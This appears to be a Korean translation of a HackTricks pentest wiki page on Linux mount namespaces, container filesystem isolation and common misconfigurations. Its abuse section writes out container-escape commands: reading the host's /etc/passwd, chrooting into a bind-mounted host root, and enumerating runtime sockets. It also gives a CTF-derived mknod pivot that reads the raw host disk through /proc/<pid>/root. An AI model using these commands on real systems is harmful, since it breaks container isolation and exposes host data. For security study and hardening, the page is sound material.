# <span class="translation-source-anchor" id="mount-namespace"></span>마운트 네임스페이스

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>개요

마운트 네임스페이스는 프로세스에 표시되는 **마운트 테이블**을 제어합니다. 루트 파일 시스템, 바인드 마운트, tmpfs 마운트, procfs 뷰, sysfs 노출, 그리고 런타임별 여러 보조 마운트가 모두 이 마운트 테이블을 통해 표현되기 때문에, 이는 컨테이너 격리에서 가장 중요한 기능 중 하나입니다. 두 프로세스가 모두 `/`, `/proc`, `/sys` 또는 `/tmp`에 접근하더라도, 해당 경로가 무엇을 가리키는지는 프로세스가 속한 마운트 네임스페이스에 따라 달라집니다.

컨테이너 보안 관점에서 마운트 네임스페이스는 흔히 “깔끔하게 준비된 애플리케이션 파일 시스템”과 “이 프로세스가 호스트 파일 시스템을 직접 보거나 영향을 줄 수 있음”을 가르는 요소입니다. 바인드 마운트, `hostPath` 볼륨, 권한이 높은 마운트 작업, 쓰기 가능한 `/proc` 또는 `/sys` 노출이 모두 이 네임스페이스와 밀접하게 관련되는 이유가 여기에 있습니다.

## <span class="translation-source-anchor" id="operation"></span>작동 방식

런타임은 컨테이너를 시작할 때 보통 새로운 마운트 네임스페이스를 만들고, 컨테이너용 루트 파일 시스템을 준비하며, 필요한 경우 procfs 및 기타 보조 파일 시스템을 마운트한 다음, 선택적으로 바인드 마운트, tmpfs 마운트, 시크릿, 구성 맵 또는 호스트 경로를 추가합니다. 프로세스가 네임스페이스 안에서 실행되기 시작하면, 프로세스에 표시되는 마운트 집합은 대체로 호스트의 기본 뷰와 분리됩니다. 호스트는 여전히 실제 기반 파일 시스템을 볼 수 있지만, 컨테이너에는 런타임이 컨테이너용으로 구성한 파일 시스템이 보입니다.

이 기능은 호스트가 모든 것을 계속 관리하는 중에도 컨테이너가 자체 루트 파일 시스템을 가진 것처럼 느끼게 해 주므로 강력합니다. 하지만 런타임이 잘못된 마운트를 노출하면 프로세스가 갑자기 호스트 리소스를 볼 수 있게 되고, 나머지 보안 모델은 이를 보호하도록 설계되지 않았을 수 있으므로 위험하기도 합니다.

## <span class="translation-source-anchor" id="lab"></span>실습

다음 명령으로 비공개 마운트 네임스페이스를 만들 수 있습니다:

```bash
sudo unshare --mount --fork bash
mount --make-rprivate /
mkdir -p /tmp/ns-lab
mount -t tmpfs tmpfs /tmp/ns-lab
mount | grep ns-lab
```

해당 네임스페이스 바깥에서 다른 셸을 열고 마운트 테이블을 확인하면, tmpfs 마운트가 격리된 마운트 네임스페이스 안에만 존재하는 것을 볼 수 있습니다. 이 실습은 마운트 격리가 추상적인 이론이 아니라 커널이 프로세스에 실제로 다른 마운트 테이블을 보여 준다는 점을 확인할 수 있어 유용합니다.
해당 네임스페이스 바깥에서 다른 셸을 열고 마운트 테이블을 확인하면, tmpfs 마운트는 격리된 마운트 네임스페이스 안에만 존재합니다.

컨테이너 내부에서는 다음과 같이 빠르게 비교할 수 있습니다:

```bash
docker run --rm debian:stable-slim mount | head
docker run --rm -v /:/host debian:stable-slim mount | grep /host
```

두 번째 예시는 런타임 구성으로 파일 시스템 경계에 얼마나 쉽게 커다란 구멍을 낼 수 있는지 보여 줍니다.

## <span class="translation-source-anchor" id="runtime-usage"></span>런타임 사용

Docker, Podman, containerd 기반 스택, CRI-O는 모두 일반 컨테이너에 비공개 마운트 네임스페이스를 사용합니다. Kubernetes는 볼륨, 투영된 시크릿, 구성 맵, `hostPath` 마운트에 같은 메커니즘을 활용합니다. Incus/LXC 환경도 마운트 네임스페이스에 크게 의존합니다. 시스템 컨테이너는 애플리케이션 컨테이너보다 더 풍부하고 실제 머신에 가까운 파일 시스템을 노출하는 경우가 많기 때문입니다.

즉, 컨테이너 파일시스템 문제를 검토할 때 대개는 고립된 Docker 특이 현상을 살펴보는 것이 아닙니다. 워크로드를 실행한 플랫폼을 통해 드러난 마운트 네임스페이스 및 런타임 구성 문제를 살펴보는 것입니다.

## <span class="translation-source-anchor" id="misconfigurations"></span>잘못된 구성

가장 명백하고 위험한 실수는 바인드 마운트를 통해 호스트 루트 파일시스템이나 다른 민감한 호스트 경로를 노출하는 것입니다. 예를 들면 `-v /:/host` 또는 Kubernetes의 쓰기 가능한 `hostPath`가 있습니다. 이 시점에서 더는 "컨테이너가 어떻게든 탈출할 수 있는가?"가 아니라 "유용한 호스트 콘텐츠 중 얼마나 많은 부분이 이미 직접 보이고 쓰기 가능한가?"가 문제입니다. 쓰기 가능한 호스트 바인드 마운트가 있으면 파일 배치, chroot, 구성 수정 또는 런타임 소켓 탐색만으로도 나머지 익스플로잇을 쉽게 진행할 수 있습니다.

또 다른 흔한 문제는 더 안전한 컨테이너 뷰를 우회하는 방식으로 호스트의 `/proc` 또는 `/sys`를 노출하는 것입니다. 이러한 파일시스템은 일반적인 데이터 마운트가 아니라 커널 및 프로세스 상태에 접근하는 인터페이스입니다. 워크로드가 호스트 버전에 직접 접근할 수 있으면 컨테이너 강화의 근간이 되는 여러 가정이 더는 제대로 적용되지 않습니다.

읽기 전용 보호도 중요합니다. 루트 파일시스템을 읽기 전용으로 설정한다고 컨테이너가 마법처럼 안전해지는 것은 아니지만, 공격자가 작업을 준비할 공간을 크게 줄이고 지속성 확보, 보조 바이너리 배치, 구성 변조를 더 어렵게 만듭니다. 반대로 루트 파일시스템이나 호스트 바인드 마운트가 쓰기 가능하면 공격자는 다음 단계를 준비할 여지를 얻게 됩니다.

## <span class="translation-source-anchor" id="abuse"></span>악용

마운트 네임스페이스를 악용할 때 공격자는 흔히 다음 네 가지 행동 중 하나를 합니다. 컨테이너 밖에 있어야 할 **호스트 데이터를 읽습니다** . 쓰기 가능한 바인드 마운트를 통해 **호스트 구성을 수정합니다** . 기능 및 seccomp 설정이 허용하면 **추가 리소스를 마운트하거나 다시 마운트합니다** . 또는 컨테이너 플랫폼 자체에 더 많은 접근 권한을 요청할 수 있게 해 주는 **강력한 소켓과 런타임 상태 디렉터리에 접근합니다** .

컨테이너가 이미 호스트 파일시스템을 볼 수 있다면 나머지 보안 모델은 즉시 달라집니다.

호스트 바인드 마운트가 의심되면 먼저 어떤 항목에 접근할 수 있는지, 쓰기가 가능한지 확인합니다:

```bash
mount | grep -E ' /host| /mnt| /rootfs|bind'
find /host -maxdepth 2 -ls 2>/dev/null | head -n 50
touch /host/tmp/ht_test 2>/dev/null && echo "host write works"
```

호스트 루트 파일시스템이 읽기-쓰기로 마운트되어 있다면 호스트에 직접 접근하는 방법은 대개 다음과 같이 간단합니다:

```bash
ls -la /host
cat /host/etc/passwd | head
chroot /host /bin/bash 2>/dev/null || echo "chroot failed"
```

직접 chroot하는 대신 권한이 높은 런타임에 접근하는 것이 목적이라면 소켓과 런타임 상태를 열거합니다:

```bash
find /host/run /host/var/run -maxdepth 2 -name '*.sock' 2>/dev/null
find /host -maxdepth 4 \( -name docker.sock -o -name containerd.sock -o -name crio.sock \) 2>/dev/null
```

`CAP_SYS_ADMIN`이 있다면 컨테이너 내부에서 새 마운트를 만들 수 있는지도 확인합니다:

```bash
mkdir -p /tmp/m
mount -t tmpfs tmpfs /tmp/m 2>/dev/null && echo "tmpfs mount works"
mount -o bind /host /tmp/m 2>/dev/null && echo "bind mount works"
```

### <span class="translation-source-anchor" id="full-example-two-shell-mknod-pivot"></span>전체 예시: 두 셸을 이용한 `mknod` 피벗

컨테이너의 루트 사용자가 블록 장치를 만들 수 있고, 호스트와 컨테이너가 유용한 방식으로 사용자 ID를 공유하며, 공격자가 이미 호스트에서 낮은 권한으로 발판을 마련한 경우에는 좀 더 특수한 악용 경로가 나타납니다. 이 상황에서 컨테이너는 `/dev/sda` 같은 장치 노드를 만들 수 있으며, 호스트의 낮은 권한 사용자도 나중에 `/proc/<pid>/root/`를 통해 해당 컨테이너 프로세스에 대응하는 장치 노드를 읽을 수 있습니다.<sup>[[1]](#references)</sup>

컨테이너 내부에서:

```bash
cd /
mknod sda b 8 0
chmod 777 sda
echo 'augustus:x:1000:1000:augustus:/home/augustus:/bin/bash' >> /etc/passwd
/bin/sh
```

호스트에서, 컨테이너 셸의 PID를 찾은 뒤 이에 대응하는 권한이 낮은 사용자로:

```bash
ps -auxf | grep /bin/sh
grep -a 'HTB{' /proc/<pid>/root/sda
```

중요한 교훈은 정확한 CTF 문자열 검색이 아닙니다. `/proc/<pid>/root/`를 통한 마운트 네임스페이스 노출로 인해, cgroup 장치 정책이 컨테이너 내부에서 장치를 직접 사용하는 것을 막았더라도 호스트 사용자가 컨테이너에서 생성한 장치 노드를 재사용할 수 있다는 점입니다.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="checks"></span>점검

이 명령들은 현재 프로세스가 실제로 어떤 파일 시스템 뷰에서 실행 중인지 보여 주기 위한 것입니다. 호스트에서 가져온 마운트, 쓰기 가능한 민감 경로, 그리고 일반적인 애플리케이션 컨테이너의 루트 파일 시스템보다 범위가 넓어 보이는 항목을 찾아보세요.

```bash
mount                               # Simple mount table overview
findmnt                             # Structured mount tree with source and target
cat /proc/self/mountinfo | head -n 40   # Kernel-level mount details
```

여기서 주목할 점:

- 호스트의 바인드 마운트, 특히 `/`, `/proc`, `/sys`, 런타임 상태 디렉터리 또는 소켓 위치는 즉시 눈에 띄어야 합니다.
- 예상치 못한 읽기-쓰기 마운트는 대개 수많은 읽기 전용 보조 마운트보다 더 중요합니다.
- `mountinfo`는 경로가 실제로 호스트에서 가져온 것인지, 오버레이를 기반으로 하는지 확인하기에 가장 좋은 곳인 경우가 많습니다.

이러한 검사를 통해 **이 네임스페이스에서 어떤 리소스를 볼 수 있는지**, **그중 어떤 것이 호스트에서 가져온 것인지**, 그리고 **어떤 것이 쓰기 가능하거나 보안에 민감한지** 확인할 수 있습니다.

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [컨테이너의 거짓말: 루트 권한 탈취와 도커 격파](https://www.kayssel.com/post/docker-security-2/)

{{#include ../../../../../banners/hacktricks-training.md}}
